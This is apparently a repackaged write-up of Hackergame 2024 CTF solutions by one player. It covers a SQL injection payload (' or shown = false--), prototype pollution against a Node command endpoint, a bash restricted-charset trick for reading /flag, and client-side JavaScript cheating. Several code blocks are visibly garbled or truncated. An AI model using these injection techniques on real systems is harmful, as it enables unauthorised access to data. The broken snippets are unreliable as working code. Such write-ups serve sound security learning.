# xiaoh

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-571EE1CE1A402726`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/xiaoh/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/xiaoh/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

下载各种输入法，多练习一下，应该就能输完了。~~不会真有人这么做吧~~ 不会打字，我还不能复制粘贴吗？抱歉，还真不行，在网页源代码中我们可以看到粘贴被禁用了： 要想解决这一问题，可以用浏览器的调试工具把 paste 相关的内容全删了，这样就可以粘贴了。

## Concept

下载各种输入法，多练习一下，应该就能输完了。~~不会真有人这么做吧~~ 不会打字，我还不能复制粘贴吗？抱歉，还真不行，在网页源代码中我们可以看到粘贴被禁用了： 要想解决这一问题，可以用浏览器的调试工具把 paste 相关的内容全删了，这样就可以粘贴了。

## Objective

Reproduce the documented solution for xiaoh and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- 喜欢做签到的 CTFer 你们好呀
- 比大小王
- 不宽的宽字符

## Tools

pwntools, file

## Phases

### analysis: 签到

下载各种输入法，多练习一下，应该就能输完了。~~不会真有人这么做吧~~ 不会打字，我还不能复制粘贴吗？抱歉，还真不行，在网页源代码中我们可以看到粘贴被禁用了： 要想解决这一问题，可以用浏览器的调试工具把 paste 相关的内容全删了，这样就可以粘贴了。

Documented artifact:

### analysis: 喜欢做签到的 CTFer 你们好呀

首先要找到招新网站，其实玩意儿就在主页底下的承办单位里~~不知道为啥这么多人找不到~~ 打开招新主页发现是个终端一样的东西，提示我们可以输 help 看可用的命令。多试几个命令，发现输入 env 可以获取第一个 flag. 输入 cat，得到提示： 说明还有隐藏文件。尝试 cd，发现要 root，这个时候加上 sudo，恭喜获得奶龙（ 输入 ls -a 可以显示隐藏文件，于是我们就能看到隐藏的 .flag 了，cat .flag 即可。

**Expected:** file not found, maybe you can consider about Members / Awards / hidden files

### analysis: 比大小王

~~快来成为口算大师~~ 可以看到我们的对手非常强大，做题飞快，我们肯定不能莽，要智取。 考虑修改 js 源码。刚开始我想的是直接 submit，但是服务器会校验答案是否正确，这一招不行；接下来考虑让对手赢不了，把时间限制改成 114514，但是服务器还是会校验，再次失败；因为服务器会校验，所以只能考虑在规定时间内做出正确答案，看到数据 fetch 之后存在本地，我打算在刷新的时候在代码里计算下一个结果，然后添加进 inputs 里，可惜这样做速度不够（从中我们可以推知，就算你手速再快也是赢不了的）。 其实在加载的时候所有数据都已经存进 data 里了，不需要等待刷新，直接读取 data.values 就行了。我怕太快又被服务器 ban 掉，所以只是添加了个作弊键： 然后按任意键，等差不多了再自己做，这样就能获得 flag 了。

```js
if (e.key === 'ArrowLeft' || e.key === 'a') {
    document.getElementById('less-than').classList.add('active');
    setTimeout(() => document.getElementById('less-than').classList.remove('active'), 200);
    chooseAnswer(' document.getElementById('greater-than').classList.remove('active'), 200);
    chooseAnswer('>');
} else {
    if (state.values[state.score1][0] ');
        state.value1 = state.values[state.score1][0];
        state.value2 = state.values[state.score1][1];
        document.getElementById('value1').textContent = state.values[state.score1][0];
        document.getElementById('value2').textContent = state.values[state.score1][1];
        updateCountdown();
    }
}
```

### analysis: 不宽的宽字符

~~小 A 是怎么做到测试无误的~~ 写个辅助函数帮助我们看文件名： 然后添加 show_bytes((byte_pointer)filename.c_str(), 24);，可以发现如果是直接输进去 Z:\\theflag（注意，题目里给 Z:\theflag，并不代表真的是这么输就行了，因为 \ 会转义，需要两个 \ 才能正常得到 \ 字符），会输出： 其实我们可以发现，后面加不加东西，根本就不影响我们能不能弄到 flag，因为代码本来就有问题！ 欸，为什么中间会有这么多 0 呢。这是因为输入的数据以 utf-8 储存，每个字符占 8 比特，也就是上面的两个 16 进制数字，经过了神奇的变化，就变成了现在这样。 要想让中间的 0 消失，我们直接输入 utf-16 的内容，就可以避免被转成这样了。可以用 Visual Studio Code 改编码方式，把 Z:\\theflag 存为 utf-16 编码。由于 utf-16 一个字符占两个字节，转成 utf-16 之后的内容没法正常显示，因为少了一个字节，用 16 进制编辑器在最后加上两个 0 就好了。

```cpp
typedef unsigned char *byte_pointer;
void show_bytes(byte_pointer start, int len) {
  int i;
  for (i = 0; i < len; i++)
    printf(" %.2x", start[i]); // line:data:show_bytes_printf
  printf("\n");
}
```

**Expected:** 5a 00 3a 00 5c 00 74 00 68 00 65 00 66 00 6c 00 61 00 67 00 0d 00 00 00

### exploitation: PowerfulShell

我们首先看一下还剩什么符号：: 0 1 2 3 4 5 6 7 8 9 + - _ | $ [] {} ~ = 用这些符号是不足以实现命令 cat /flag 的，我们至少需要字母。 最开始我考虑获取 \ 来对八进制数字进行转义获取字母，但发现 \ 很难获取。 我们可以通过 ${var:a:b} 来截取变量中的字符，而首先我们需要一个可获取的字符串并存入变量。 执行 _1=~，我们就获得了 /players，这还不够，我们还需要更多字符。 于是尝试截取字母 p 和 s，组成 ps，并将输出捕获，这样就有了更多字符，从中我们仍然得不到 flag 这个字符串，但我们有了 cd 和 ls。 来到根目录，捕获 ls 的输出，这样字母就足够了。 变量参考：

```bash
_1=~
_2=${_1:1:1}
_3=${_1:7:1}
_4=`$_2$_3`
_5=${_4:56:1}
_6=${_4:58:1}
_7=${_1:$[1-1]:1}
_8=$[1-1] // 替代 0
_9=${_4:1${_8}1:1}
_11=`$_9$_3 $_7`
_12=${_11:19:1}
_13=${_11:7:1}
_14=${_11:17:4}
```

### analysis: Node.js is Web Scale

我先把 set 操作时可能会影响我的 JSON.stringify 干掉，改成直接传没转义过的字符串。 分析源代码我们发现，唯一可能让我们执行 cat /flag 的地方在这里： 但是我们发现 cmds 似乎已经写死了。拷打 LLM 之后，LLM 告诉我这里有原型链污染的问题，{} 实际上是一个对象（如果你往键里塞 ...，按 . 分割之后再获取，就会输出 {} 的类型 Object 了），而它有额外的属性 proto，这个属性继承自 Object，在分割输入的键值时如果没有滤掉这个属性，在设置的时候其实设置的是 Object 对象的 proto 属性，这会导致所有继承于 Object 的对象 proto 都变掉，这样就可以修改 cmds 了。

```js
app.get("/execute", (req, res) => {
  const key = req.query.cmd;
  const cmd = cmds[key];
  res.setHeader("content-type", "text/plain");
  res.send(execSync(cmd).toString());
});
```

### analysis: PaoluGPT

从小题名字上我们就可以猜出大概的做法了。 第一题毕竟是 『千里挑一』 嘛，flag 肯定就藏在这些网页里了。只要你有耐心可以一个个去找，当然，更好的方法是爬虫。 第二题，『未知』的东西一定不在这个列表里，我最开始尝试随机生成 UUID 然后访问，但算了算发现地球爆炸都跑不完，所以放弃了这种做法。 分析代码我们可以发现，这里的 conversation_id 是直接替换进去的，没有经过转义，所以会存在 SQL 注入的风险。上面有查找 shown = true 的，要想“窥探未知”，自然就是找 shown = false 的了。 在地址栏中把 conversation_id= 后面改成 ' or shown = false-- 即可。

```py
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

### analysis: 优雅的不等式

知乎搜索『量化调酒师』，他有篇文章刚好能解决这题。 我们需要写脚本来自动生成式子，这可以用 ai 来辅助。 注意如果直接用网页复制粘贴，连接会超时被切断，需要使用一些方法（比如 pwntools）来上传。 以及 $n$ 的迭代，虽然不知道为什么，但是 $n = 3$ 跑得奇慢，建议直接用 $2^k$ 来作为 $n$。特别地，当到了 $37$ 个测试点以后，$n$ 为 128，生成的字符串会太长，可以适当降低 $n$。 ~~非常烂的~~参考代码：

```py
from sympy import symbols
from sympy import expand, simplify, collect, solve, solveset
from sympy import integrals
from sympy import log, pi
from sympy import factor_terms
from sympy import Eq, Interval
from pwn import remote
import time, re

conn = remote('{target_ip}', 14514)
token = b'input_your_token'
conn.send(token)
conn.send(b'\n')
conn.recvline()
conn.recvline()
conn.sendline(b'4*((1-x**2)**(1/2)-(1-x))')
conn.recvline()
conn.recvline()
conn.sendline(b'x**2*(x - 1)**2*(15*x**2 - 2*x + 15)/(x**2 + 1)')
conn.recvline()
conn.recvline()
conn.recvline()

x = symbols('x')
a, b, c = symbols('a b c')
n = symbols('n')

formula = (x**n * (1-x)**n * (a + b*x + c*x*x))/(1+x**2)

cnt: int = 3

while True:
    print("testcase", cnt)
    cnt += 1
    line = conn.recvline()
    response = line.decode('utf-8')
    print(response.strip('\n'))

    pattern = r'\d+/\d+'
    matches = re.findall(pattern, response)
    numbers = matches[0].split('/')

    p: int = int(numbers[0])
    q: int = int(numbers[1])

    domain = Interval(0, 1)
    cur_n: int = 32

    if (cnt > 18 and cnt  30 and cnt = 37):
        cur_n = 112

    while True:
        print(cur_n, end=' ')
        cur_formula = formula.subs({n: cur_n})
        integraled_formula = integrals.integrate(cur_formula, (x, 0, 1))
        integraled_formula = simplify(integraled_formula)

        pi_formula = integraled_formula.coeff(pi)
        log2_formula = integraled_formula.coeff(log(2))
        other_formula = integraled_formula.subs({pi: 0, log(2): 0})

        solutions = solve(
            (
                Eq(pi_formula, q),
                Eq(log2_formula, 0),
                Eq(other_formula, -p)
            ), (a, b, c)
        ) 

        solution = cur_formula.subs(solutions)
        result = cur_formula.subs(solutions)/q
        result = simplify(result)

        f = (a + b*x + c*x*x).subs(solutions)
        formula_str = str(result).replace(' ', '')
        if (solveset(f >= 0, x, domain) != domain):
            cur_n *= 2
            continue
        if (len(formula_str) > 400 and cnt >= 37):
            print(len(formula_str), end='! ')
            expanded_str = str(expand(formula_str))
            if (len(expanded_str) <= 400):
                formula_str = expanded_str
            else:
                cur_n += 4
                continue
        print('\n')
        print(formula_str)
        print(len(formula_str))
        conn.sendline(formula_str)
        conn.recvline()
        break
```

### analysis: 关灯

前三小题其实就是 OI 题，经典的关灯问题，转化成求解异或线性方程组，然后进行高斯消元。参考代码（灯的状态手动填一下）：

```cpp
#include 
#include 
#include 
#include 

using namespace std;

const int n = 11;
const int tot = n * n * n;
bool result[n + 1][n + 1][n + 1];
bool M[tot + 1][tot + 2];

int conv(int x, int y, int z) {
    return (x - 1) * n * n + (y - 1) * n + z;
}

void generateMatrix(){
    for (int i = 1; i  1) {
                    M[index][conv(i - 1, j, k)] = true;
                }
                if (i  1) {
                    M[index][conv(i, j - 1, k)] = true;
                }
                if (j  1) {
                    M[index][conv(i, j, k - 1)] = true;
                }
                if (k < n) {
                    M[index][conv(i, j, k + 1)] = true;
                }
                M[index][n*n*n+1] = result[i][j][k];
            }
        }
    }
}

void gauss() {
    int tot = n*n*n;
    for (int i = 1; i <= tot; i++) {
        int k = i;
        for (int j = i+1; j <= tot; j++) if (M[j][i] == 1) k = j;
        int now = M[k][i];
        if (k != i) for (int j = i; j <= tot + 1; j++) swap(M[i][j],M[k][j]);
        for (int k = 1; k <= tot; k++) if (k != i && M[k][i]) {
            for (int j = i; j <= tot + 1;j++) M[k][j] = M[k][j] ^ M[i][j];
        }
    }
}

int main() {
    std::string input = "input_light_status";
    for (int i = 1; i <= n; i++) {
        for (int j = 1; j <= n; j++) {
            for (int k = 1; k <= n; k++) {
                result[i][j][k] = input[(i - 1) * n * n + (j - 1) * n + k - 1] == '1';
            }
        }
    }
    generateMatrix();
    gauss();

    for (int i = 1; i <= tot; i++) {
        cout << M[i][tot + 1];
    }
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/xiaoh/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/xiaoh/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
